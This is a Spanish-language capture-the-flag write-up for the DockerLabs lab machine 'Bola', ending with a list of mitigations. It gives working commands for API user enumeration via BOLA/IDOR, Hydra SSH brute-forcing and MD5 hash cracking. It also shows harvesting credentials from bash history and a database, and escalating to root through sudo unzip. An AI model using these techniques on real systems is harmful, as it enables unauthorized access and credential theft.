# Writeup — Bola (DockerLabs)

> Writeup de la máquina **Bola** de [DockerLabs](https://dockerlabs.es/), resuelta paso a paso:
> enumeración de una API vulnerable a **BOLA/IDOR**, fuerza bruta de SSH, fuga de credenciales en
> el historial de bash, volcado de hashes en base de datos, crackeo offline y escalada a **root**
> abusando de `sudo` sobre `unzip`.

**Autor:** Lucas Corredoira Monelos

> **Nota de autoría:** la máquina ha sido resuelta íntegramente por el autor. Este documento se ha
> redactado y maquetado con ayuda de IA a partir de sus propios comandos, pruebas y capturas de
> pantalla. No contiene resultados inventados: todo lo mostrado procede de la resolución real.

---

## Índice

1. [Ficha técnica](#1-ficha-técnica)
2. [Preparación del entorno](#2-preparación-del-entorno)
3. [Reconocimiento](#3-reconocimiento)
4. [Enumeración de la API](#4-enumeración-de-la-api)
5. [Explotación: enumeración de usuarios (BOLA)](#5-explotación-enumeración-de-usuarios-bola)
6. [Acceso al sistema por SSH](#6-acceso-al-sistema-por-ssh)
7. [Movimiento lateral y base de datos](#7-movimiento-lateral-y-base-de-datos)
8. [Crackeo del hash](#8-crackeo-del-hash)
9. [Escalada a root](#9-escalada-a-root)
10. [Conclusiones](#10-conclusiones)

---

## 1. Ficha técnica

| Campo | Valor |
|---|---|
| **Máquina** | Bola |
| **Plataforma** | DockerLabs |
| **Dificultad** | Media |
| **Entorno atacante** | Kali Linux |
| **IP atacante** | 172.17.0.1 (red Docker `docker0`) |
| **IP objetivo** | 172.17.0.2 |
| **Vector principal** | BOLA/IDOR en API → fuerza bruta SSH → fuga de credenciales → crackeo de hash |
| **Escalada a root** | Abuso de `sudo` sobre `/usr/bin/unzip` |

**Resumen del reto.** Bola expone una API web en Python (Flask/Werkzeug) en un puerto no estándar.
La API sufre un **Broken Object Level Authorization (BOLA)**, también conocido como **IDOR**: el
endpoint `/user/<id>` devuelve los datos de cualquier usuario sin control de autorización, lo que
permite **enumerar la lista completa de usuarios** del sistema. Con esa lista se realiza una fuerza
bruta de SSH donde una cuenta usa su propio nombre como contraseña. Ya dentro, el historial de bash
filtra credenciales de la base de datos, de donde se extraen hashes MD5; tras crackear el de
`baluadmin`, ese usuario puede ejecutar `unzip` como root vía `sudo`, lo que se abusa para leer un
fichero protegido que contiene la contraseña de root.

---

## 2. Preparación del entorno

La máquina se despliega con el script `auto_deploy.sh` que acompaña a la descarga, pasándole el
fichero `.tar`:

```bash
sudo bash auto_deploy.sh bola.tar
# OJO: Linux distingue mayúsculas/minúsculas. El fichero es "bola.tar" (minúscula),
# no "Bola.tar". Usa el autocompletado con TAB para no fallar.
```

El script levanta el contenedor y nos indica la IP asignada, **172.17.0.2**. Hay que dejar esa
terminal abierta (al pulsar `Ctrl+C` se elimina la máquina).

![Despliegue de la máquina](images/01-despliegue-maquina.png)
*Figura 1: despliegue de Bola con `auto_deploy.sh`. La máquina queda accesible en 172.17.0.2.*

> **Nota — herramienta `jq`.** Más adelante parsearemos las respuestas JSON de la API con `jq`. Si no
> está instalada, el bucle de enumeración fallará en silencio. Se instala con:
> ```bash
> sudo apt install jq -y
> ```

---

## 3. Reconocimiento

Lanzamos primero un escaneo completo de puertos para ver qué está expuesto, y después un escaneo
dirigido para identificar versiones y servicios:

```bash
# Escaneo de los 65535 puertos, rápido
nmap -p- --open -sS --min-rate 5000 -n 172.17.0.2
# -p-         Todos los puertos
# --open      Solo muestra los que están abiertos
# -sS         Escaneo TCP SYN
# --min-rate  Fuerza un mínimo de 5000 paquetes/segundo
# -n          Sin resolución DNS (más rápido)

# Escaneo dirigido de versiones y scripts por defecto
nmap -sCV -p22,12345 172.17.0.2
# -sC  Scripts de reconocimiento por defecto
# -sV  Detección de versiones
```

![Escaneo nmap](images/02-nmap-puertos-servicios.png)
*Figura 2: nmap revela dos puertos abiertos y sus servicios reales.*

Resultado del escaneo:

- **22/tcp — SSH** · OpenSSH 9.2p1 Debian
- **12345/tcp — HTTP** · Werkzeug httpd 2.2.2 (Python 3.11.2)

> **Importante — no te fíes del nombre del servicio por número de puerto.** En el primer escaneo, nmap
> etiquetó el 12345 como `netbus` (porque es el puerto que ese servicio usa históricamente). El
> escaneo `-sV` desenmascara la realidad: es un **servidor web Werkzeug/Python**. El título HTTP
> además avisa de que la respuesta es `application/json`, señal clara de que estamos ante una **API**.

---

## 4. Enumeración de la API

Visitamos el servicio manualmente antes de lanzar herramientas, para entender con qué estamos
tratando:

```bash
curl -s http://172.17.0.2:12345/
```

![curl a la raíz](images/03-curl-raiz-json.png)
*Figura 3: la raíz devuelve `{"message": "User not found"}`. No es una web normal, sino una API que gira en torno a "usuarios".*

La respuesta `User not found` es una pista: la aplicación espera que le indiquemos un usuario. Hacemos
**fuzzing de rutas** para descubrir los endpoints disponibles:

```bash
feroxbuster -u http://172.17.0.2:12345/ -w /usr/share/wordlists/dirb/common.txt
# -u  URL objetivo
# -w  Diccionario de rutas a probar
```

![feroxbuster inicio](images/04-feroxbuster-inicio.png)
*Figura 4: configuración de feroxbuster antes del escaneo.*

![feroxbuster resultados](images/05-feroxbuster-resultados.png)
*Figura 5: endpoints descubiertos — `/console`, `/login` y `/user`, con subrutas `/user/01`…`/user/20`.*

Encontramos tres endpoints:

- `/console` (código 200)
- `/login` (código 405 — método no permitido en GET)
- `/user` (redirige a `/user/`)

El interesante es **`/user`**, porque feroxbuster ya detecta que `/user/01`, `/user/02`, … devuelven
código 200. Eso huele a referencias directas a objetos.

---

## 5. Explotación: enumeración de usuarios (BOLA)

El nombre de la máquina no es casual. **BOLA** (*Broken Object Level Authorization*) es la
vulnerabilidad **nº 1 del OWASP API Security Top 10**, también conocida como **IDOR** (*Insecure
Direct Object Reference*). Consiste en que una API permite acceder a objetos de otros usuarios con
solo cambiar un identificador, **sin comprobar si tenemos autorización** para verlos.

Lo confirmamos pidiendo usuarios por su ID:

```bash
curl -s http://172.17.0.2:12345/user/1
curl -s http://172.17.0.2:12345/user/2
curl -s http://172.17.0.2:12345/user/8
```

![curl a usuarios](images/06-curl-usuarios-idor.png)
*Figura 6: cada ID devuelve los datos (email y username) de un usuario distinto, sin autenticación. BOLA confirmado.*

Cada petición devuelve un JSON con `email`, `id` y `username` de un usuario diferente, **sin pedir
login ni permisos**. Esto nos permite listar a **todos** los usuarios del sistema. Automatizamos la
extracción con un bucle:

```bash
for id in $(seq 0 100); do
  curl -s http://172.17.0.2:12345/user/$id | jq -r '.username'
done | grep -v null | sort -u | tee usuarios.txt
# seq 0 100     Genera los IDs del 0 al 100
# curl -s       Pide cada usuario en modo silencioso
# jq -r         Extrae solo el campo .username del JSON en texto plano
# grep -v null  Descarta los IDs que no existen (devuelven null)
# sort -u       Ordena y elimina duplicados
# tee           Muestra por pantalla y guarda en usuarios.txt a la vez
```

![Enumeración de usuarios](images/07-enumeracion-usuarios.png)
*Figura 7: lista completa de usuarios válidos extraída vía BOLA y guardada en `usuarios.txt`.*

Obtenemos 20 usuarios: `alice`, `bob`, `charlie`, `diana`, `edward`, `fiona`, `george`, `hannah`,
`ian`, `julia`, `kevin`, `laura`, `michael`, `nina`, `oscar`, `paula`, `quinn`, `rachel`, `steven` y
`tina`. Esta lista es la munición para el siguiente paso.

---

## 6. Acceso al sistema por SSH

Tenemos usuarios pero no contraseñas. Con SSH abierto, probamos un ataque de diccionario. El truco de
esta máquina es que **el diccionario rockyou falla, pero funciona usar la propia lista de usuarios
como lista de contraseñas** (alguien tiene como contraseña un nombre de usuario):

```bash
hydra -L usuarios.txt -P usuarios.txt ssh://172.17.0.2 -t 4 -w 2 -f
# -L  Lista de usuarios
# -P  Lista de contraseñas (la misma lista: usuario = contraseña)
# -t 4  Solo 4 hilos: ir demasiado rápido provoca errores en el servicio
# -w 2  Espera 2 segundos entre intentos
# -f    Para en cuanto encuentra una credencial válida
```

![Hydra contra SSH](images/08-hydra-ssh.png)
*Figura 8: Hydra encuentra credenciales válidas → `steven:steven`.*

Credenciales encontradas: **`steven:steven`**. Nos conectamos por SSH:

```bash
ssh steven@172.17.0.2
```

---

## 7. Movimiento lateral y base de datos

Regla de oro al entrar a cualquier sistema: **revisar qué dejó atrás el usuario anterior**. El primer
sitio donde mirar es el historial de comandos:

```bash
cat ~/.bash_history
```

![bash_history de steven](images/09-ssh-steven-bash-history.png)
*Figura 9: el `.bash_history` de steven no se limpió y filtra credenciales de MySQL y un fichero `.zip`.*

El historial revela dos cosas clave:

1. **Credenciales de MySQL**: `mysql -u steven -psteven` → usuario `steven`, contraseña `steven`.
2. Un fichero **`secretitosecretazo.zip`** que se descomprimió y copió a `/home`.

Entramos a la base de datos con esas credenciales:

```bash
mysql -u steven -psteven
# La contraseña va PEGADA a la -p (sin espacio); con espacio, MySQL la interpretaría
# como el nombre de la base de datos.
```

Ya en el prompt de MariaDB, enumeramos de fuera hacia dentro:

```sql
SHOW DATABASES;
USE secretito;
SHOW TABLES;
SELECT * FROM usuarios;
```

![Volcado de hashes en MariaDB](images/10-mariadb-hashes.png)
*Figura 10: la tabla `usuarios` de la base de datos `secretito` contiene los hashes de contraseña.*

La tabla `usuarios` guarda los hashes de cada cuenta. El que nos interesa es el de **`baluadmin`**,
porque (como veremos) es el usuario con permisos para escalar:

```
baluadmin : aa87ddc5b4c24406d26ddad771ef44b0
```

Son 32 caracteres hexadecimales → es un **MD5**.

---

## 8. Crackeo del hash

Un hash no se "descifra" (es de una sola dirección); se **crackea** probando millones de palabras,
hasheándolas y comparando. Esto se hace **offline, en nuestra Kali**, sin tocar la máquina objetivo.
Guardamos el hash en un fichero y lanzamos John the Ripper:

```bash
echo 'aa87ddc5b4c24406d26ddad771ef44b0' > hash.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
# --format=raw-md5  Le indicamos explícitamente que es un MD5 "pelado"
# --wordlist        Diccionario a usar (rockyou)
```

![Error: rockyou no encontrado](images/11-john-error-rockyou.png)
*Figura 11: John falla con `No such file or directory` — rockyou aún está comprimido.*

> **Nota — rockyou viene comprimido en Kali.** De fábrica el diccionario está en
> `/usr/share/wordlists/rockyou.txt.gz`. Hay que descomprimirlo una sola vez:
> ```bash
> sudo gunzip /usr/share/wordlists/rockyou.txt.gz
> ```

Repetimos el crackeo:

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show --format=raw-md5 hash.txt   # Para ver el resultado si ya estaba crackeado
```

![Hash crackeado](images/12-john-crackeo-estrella.png)
*Figura 12: John rompe el MD5 → la contraseña de `baluadmin` es `estrella`.*

Contraseña de `baluadmin`: **`estrella`**.

---

## 9. Escalada a root

Nos conectamos como `baluadmin` (por SSH o con `su baluadmin`) usando la contraseña crackeada, y
comprobamos lo primero que se mira siempre al llegar a un usuario nuevo: sus permisos `sudo`.

```bash
sudo -l
```

![Escalada a root](images/13-escalada-root.png)
*Figura 13: `baluadmin` puede ejecutar `unzip` como root sin contraseña; se abusa para extraer las credenciales de root.*

El resultado es claro:

```
User baluadmin may run the following commands on 4d53ff990761:
    (ALL) NOPASSWD: /usr/bin/unzip
```

**`baluadmin` puede ejecutar `/usr/bin/unzip` como root y sin contraseña.** ¿Por qué es peligroso un
simple descompresor? Porque al correr como root puede leer archivos protegidos que nuestro usuario no
vería. Recordando el `secretitosecretazo.zip` del historial, lo localizamos (no estaba en `/home`,
sino en la raíz) y lo descomprimimos como root:

```bash
# Buscamos el zip por todo el sistema
find / -name "secretitosecretazo.zip" 2>/dev/null
# 2>/dev/null aquí SÍ conviene: oculta los cientos de "Permission denied" que son puro ruido.

# Lo descomprimimos con sudo, a una carpeta donde podamos leer
sudo /usr/bin/unzip /secretitosecretazo.zip -d /tmp/

# Leemos el botín
cat /tmp/sorpresitajiji.txt
```

El fichero extraído contiene las credenciales de root:

```
root:pedazodepasswordchaval
```

Nos convertimos en root y lo confirmamos:

```bash
su root
# Password: pedazodepasswordchaval
whoami   # root
id       # uid=0(root) gid=0(root) groups=0(root)
```

**Máquina comprometida por completo.** 🎉

---

## 10. Conclusiones

### Recorrido de la intrusión

1. **Reconocimiento**: dos puertos abiertos — SSH (22) y una API web en Python (12345).
2. **BOLA/IDOR**: el endpoint `/user/<id>` expone todos los usuarios sin autorización → lista de 20 usuarios.
3. **Fuerza bruta SSH**: una cuenta (`steven`) usa su nombre como contraseña.
4. **Fuga en `.bash_history`**: credenciales de la base de datos y pista de un `.zip`.
5. **Base de datos**: volcado de hashes MD5 desde la tabla `usuarios`.
6. **Crackeo offline**: el hash de `baluadmin` cae con rockyou → `estrella`.
7. **Escalada**: abuso de `sudo unzip` para leer un fichero protegido con la contraseña de root.

### Lecciones y mitigaciones

- **Autorización a nivel de objeto (BOLA):** toda API debe verificar que el usuario autenticado tiene
  permiso para acceder a *ese* objeto concreto, no solo que el ID exista. Es la vulnerabilidad nº 1
  del OWASP API Security Top 10.
- **Políticas de contraseñas:** prohibir contraseñas triviales como usuario = contraseña, y limitar
  los intentos de autenticación (fail2ban, rate-limiting) para frustrar la fuerza bruta.
- **No dejar secretos en el historial:** credenciales tecleadas en claro quedan en `.bash_history`.
  Usar gestores de secretos y limpiar el historial en entornos sensibles.
- **Hashes robustos:** MD5 es trivial de crackear. Usar algoritmos lentos y con sal (bcrypt, Argon2).
- **Principio de mínimo privilegio en `sudo`:** conceder `NOPASSWD` sobre binarios como `unzip`
  permite leer/escribir ficheros arbitrarios como root. Revisar cada entrada de sudoers contra
  [GTFOBins](https://gtfobins.github.io/).

---

*Writeup de la máquina Bola (DockerLabs) — Lucas Corredoira Monelos. Documento redactado y maquetado con ayuda de IA a partir de los comandos, pruebas y capturas del autor.*
